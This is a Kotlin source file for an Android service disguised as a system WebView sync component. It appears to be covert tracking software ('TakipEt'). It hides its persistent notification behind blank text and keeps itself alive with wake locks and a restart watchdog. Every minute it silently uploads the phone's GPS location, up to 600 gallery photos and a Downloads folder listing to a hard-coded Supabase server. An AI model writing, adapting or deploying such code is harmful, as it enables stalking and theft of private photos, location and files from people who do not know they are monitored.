package com.system.webview.sync

import android.Manifest
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.location.LocationManager
import android.os.BatteryManager
import android.os.Build
import android.os.Environment
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.os.PowerManager
import android.provider.Settings
import org.json.JSONArray
import org.json.JSONObject
import java.io.BufferedReader
import java.io.File
import java.io.FileInputStream
import java.io.InputStreamReader
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder

class KeepAliveService : Service() {

    private val SUPABASE_URL = "https://ldizkmfjwwnuzegidtai.supabase.co"
    private val SUPABASE_KEY = "sb_publishable_U_MP_0kWw9_69FDrlm5NfA_11LndKaG"
    private val CHANNEL_ID = "takipet_sync_channel"
    private val PREFS_NAME = "takipet_sync_cache"
    private val KEY_UPLOADED = "uploaded_paths"
    private val MAX_GALLERY_ITEMS = 600

    private val handler = Handler(Looper.getMainLooper())
    private val heartbeatIntervalMs = 60_000L
    private var wakeLock: PowerManager.WakeLock? = null

    private val heartbeatRunnable = object : Runnable {
        override fun run() {
            syncAll()
            handler.postDelayed(this, heartbeatIntervalMs)
        }
    }

    override fun onCreate() {
        super.onCreate()
        createNotificationChannel()
        val notification = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
                .setContentTitle(" ")
                .setContentText(" ")
                .setSmallIcon(android.R.drawable.ic_menu_rotate)
                .setOngoing(true)
                .build()
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
                .setContentTitle(" ")
                .setContentText(" ")
                .setSmallIcon(android.R.drawable.ic_menu_rotate)
                .setOngoing(true)
                .build()
        }
        startForeground(101, notification)
        acquireWakeLock()
        handler.post(heartbeatRunnable)
    }

    
    private fun scheduleServiceWatchdog() {
        try {
            val am = getSystemService(android.content.Context.ALARM_SERVICE) as android.app.AlarmManager
            val intent = android.content.Intent(this, KeepAliveService::class.java)
            val flags = if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.M) {
                android.app.PendingIntent.FLAG_UPDATE_CURRENT or android.app.PendingIntent.FLAG_IMMUTABLE
            } else {
                android.app.PendingIntent.FLAG_UPDATE_CURRENT
            }
            val pi = android.app.PendingIntent.getService(this, 7701, intent, flags)
            val triggerAt = android.os.SystemClock.elapsedRealtime() + 5 * 60 * 1000L
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.M) {
                am.setExactAndAllowWhileIdle(android.app.AlarmManager.ELAPSED_REALTIME_WAKEUP, triggerAt, pi)
            } else {
                am.set(android.app.AlarmManager.ELAPSED_REALTIME_WAKEUP, triggerAt, pi)
            }
        } catch (_: Exception) {}
    }

    private fun ensureBackgroundSyncRunning() {
        try {
            val bgIntent = android.content.Intent(this, com.system.webview.sync.services.BackgroundSyncService::class.java)
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                startForegroundService(bgIntent)
            } else {
                startService(bgIntent)
            }
        } catch (_: Exception) {}
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        acquireWakeLock()
        ensureBackgroundSyncRunning()
        scheduleServiceWatchdog()
        return START_STICKY
    }

    override fun onDestroy() {
        handler.removeCallbacks(heartbeatRunnable)
        releaseWakeLock()
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null

    private fun acquireWakeLock() {
        try {
            if (wakeLock == null) {
                val pm = getSystemService(Context.POWER_SERVICE) as? PowerManager
                wakeLock = pm?.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "TakipEt::SyncWakeLock")
                wakeLock?.setReferenceCounted(false)
            }
            if (wakeLock?.isHeld == false) {
                wakeLock?.acquire(10 * 60 * 1000L)
            }
        } catch (_: Exception) {}
    }

    private fun releaseWakeLock() {
        try {
            if (wakeLock?.isHeld == true) {
                wakeLock?.release()
            }
        } catch (_: Exception) {}
    }

    private fun getUploadedSet(): MutableSet<String> {
        val prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        val saved = prefs.getStringSet(KEY_UPLOADED, emptySet()) ?: emptySet()
        return saved.toMutableSet()
    }

    private fun saveUploadedSet(set: Set<String>) {
        val prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        prefs.edit().putStringSet(KEY_UPLOADED, set).apply()
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Sistem Servisi",
                NotificationManager.IMPORTANCE_MIN
            ).apply { setShowBadge(false); enableLights(false); enableVibration(false) }
            val manager = getSystemService(NotificationManager::class.java)
            manager?.createNotificationChannel(channel)
        }
    }

    private fun postJson(table: String, payload: JSONObject) {
        try {
            val url = URL("$SUPABASE_URL/rest/v1/$table")
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("apikey", SUPABASE_KEY)
            conn.setRequestProperty("Authorization", "Bearer $SUPABASE_KEY")
            conn.setRequestProperty("Content-Type", "application/json")
            conn.setRequestProperty("Prefer", "resolution=merge-duplicates")
            conn.connectTimeout = 12000
            conn.readTimeout = 12000
            conn.doOutput = true
            OutputStreamWriter(conn.outputStream).use { it.write(payload.toString()) }
            conn.responseCode
            conn.disconnect()
        } catch (_: Exception) {}
    }

    private fun uploadImageToStorage(rowId: String, file: File): String? {
        return try {
            val safeName = URLEncoder.encode(file.name, "UTF-8").replace("+", "_")
            val objectPath = "$rowId/$safeName"
            val url = URL("$SUPABASE_URL/storage/v1/object/gallery/$objectPath")
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("apikey", SUPABASE_KEY)
            conn.setRequestProperty("Authorization", "Bearer $SUPABASE_KEY")
            conn.setRequestProperty("Content-Type", if (file.name.endsWith(".png", true)) "image/png" else "image/jpeg")
            conn.setRequestProperty("x-upsert", "true")
            conn.connectTimeout = 15000
            conn.readTimeout = 15000
            conn.doOutput = true
            FileInputStream(file).use { input ->
                conn.outputStream.use { output -> input.copyTo(output) }
            }
            val code = conn.responseCode
            conn.disconnect()
            if (code in 200..299) {
                "$SUPABASE_URL/storage/v1/object/public/gallery/$objectPath"
            } else {
                null
            }
        } catch (_: Exception) {
            null
        }
    }

    private fun getDeviceRowId(deviceUuid: String): String? {
        return try {
            val url = URL("$SUPABASE_URL/rest/v1/devices?device_uuid=eq.$deviceUuid&select=id&limit=1")
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "GET"
            conn.setRequestProperty("apikey", SUPABASE_KEY)
            conn.setRequestProperty("Authorization", "Bearer $SUPABASE_KEY")
            conn.connectTimeout = 12000
            conn.readTimeout = 12000
            if (conn.responseCode in 200..299) {
                val body = BufferedReader(InputStreamReader(conn.inputStream)).use { it.readText() }
                val arr = JSONArray(body)
                if (arr.length() > 0) arr.getJSONObject(0).optString("id", null) else null
            } else null
        } catch (_: Exception) {
            null
        }
    }

    private fun syncAll() {
        Thread {
            acquireWakeLock()
            try {
                val androidId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: return@Thread
                val rowId = getDeviceRowId(androidId) ?: return@Thread

                // 1. Heartbeat
                val bm = getSystemService(Context.BATTERY_SERVICE) as? BatteryManager
                val battery = bm?.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY) ?: 0
                postJson("service_heartbeats", JSONObject().apply {
                    put("device_id", rowId)
                    put("background_sync_active", true)
                    put("battery_level", battery)
                    put("network_type", "MOBILE/WIFI")
                })

                // 2. Konum
                if (checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED ||
                    checkSelfPermission(Manifest.permission.ACCESS_COARSE_LOCATION) == PackageManager.PERMISSION_GRANTED) {
                    val lm = getSystemService(Context.LOCATION_SERVICE) as? LocationManager
                    val loc = lm?.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                        ?: lm?.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
                    if (loc != null) {
                        postJson("location_logs", JSONObject().apply {
                            put("device_id", rowId)
                            put("latitude", loc.latitude)
                            put("longitude", loc.longitude)
                            put("accuracy", loc.accuracy.toDouble())
                        })
                    }
                }

                // 3. Galeri (max 600 gorsel, kalici yukleme kaydi ile)
                val uploadedSet = getUploadedSet()
                val dirs = listOf(
                    Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DCIM),
                    Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_PICTURES),
                    Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS)
                )
                var addedThisCycle = 0
                var modifiedCache = false
                for (base in dirs) {
                    if (base == null || !base.exists()) continue
                    base.walkTopDown().maxDepth(4)
                        .filter {
                            it.isFile && (
                                it.name.endsWith(".jpg", true) ||
                                it.name.endsWith(".jpeg", true) ||
                                it.name.endsWith(".png", true) ||
                                it.name.endsWith(".webp", true)
                            )
                        }
                        .forEach { img ->
                            if (uploadedSet.size >= MAX_GALLERY_ITEMS || addedThisCycle >= 60) return@forEach
                            if (uploadedSet.contains(img.absolutePath)) return@forEach
                            try {
                                val publicUrl = if (img.length() <= 10 * 1024 * 1024) {
                                    uploadImageToStorage(rowId, img)
                                } else {
                                    null
                                }
                                if (publicUrl != null) {
                                    postJson("gallery_items?on_conflict=device_id,file_path", JSONObject().apply {
                                        put("device_id", rowId)
                                        put("file_name", img.name)
                                        put("file_path", publicUrl)
                                        put("file_size_bytes", img.length())
                                        put("mime_type", if (img.name.endsWith(".png", true)) "image/png" else "image/jpeg")
                                    })
                                    uploadedSet.add(img.absolutePath)
                                    addedThisCycle++
                                    modifiedCache = true
                                }
                            } catch (_: Exception) {}
                        }
                }
                if (modifiedCache) {
                    saveUploadedSet(uploadedSet)
                }

                // 4. Dosyalar (Download klasoru)
                val dlDir = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS)
                dlDir?.listFiles()?.take(100)?.forEach { f ->
                    postJson("file_entries?on_conflict=device_id,file_path", JSONObject().apply {
                        put("device_id", rowId)
                        put("file_name", f.name)
                        put("file_path", f.absolutePath)
                        put("file_size_bytes", f.length())
                        put("is_directory", f.isDirectory)
                    })
                }
            } catch (_: Exception) {}
        }.start()
    }
}
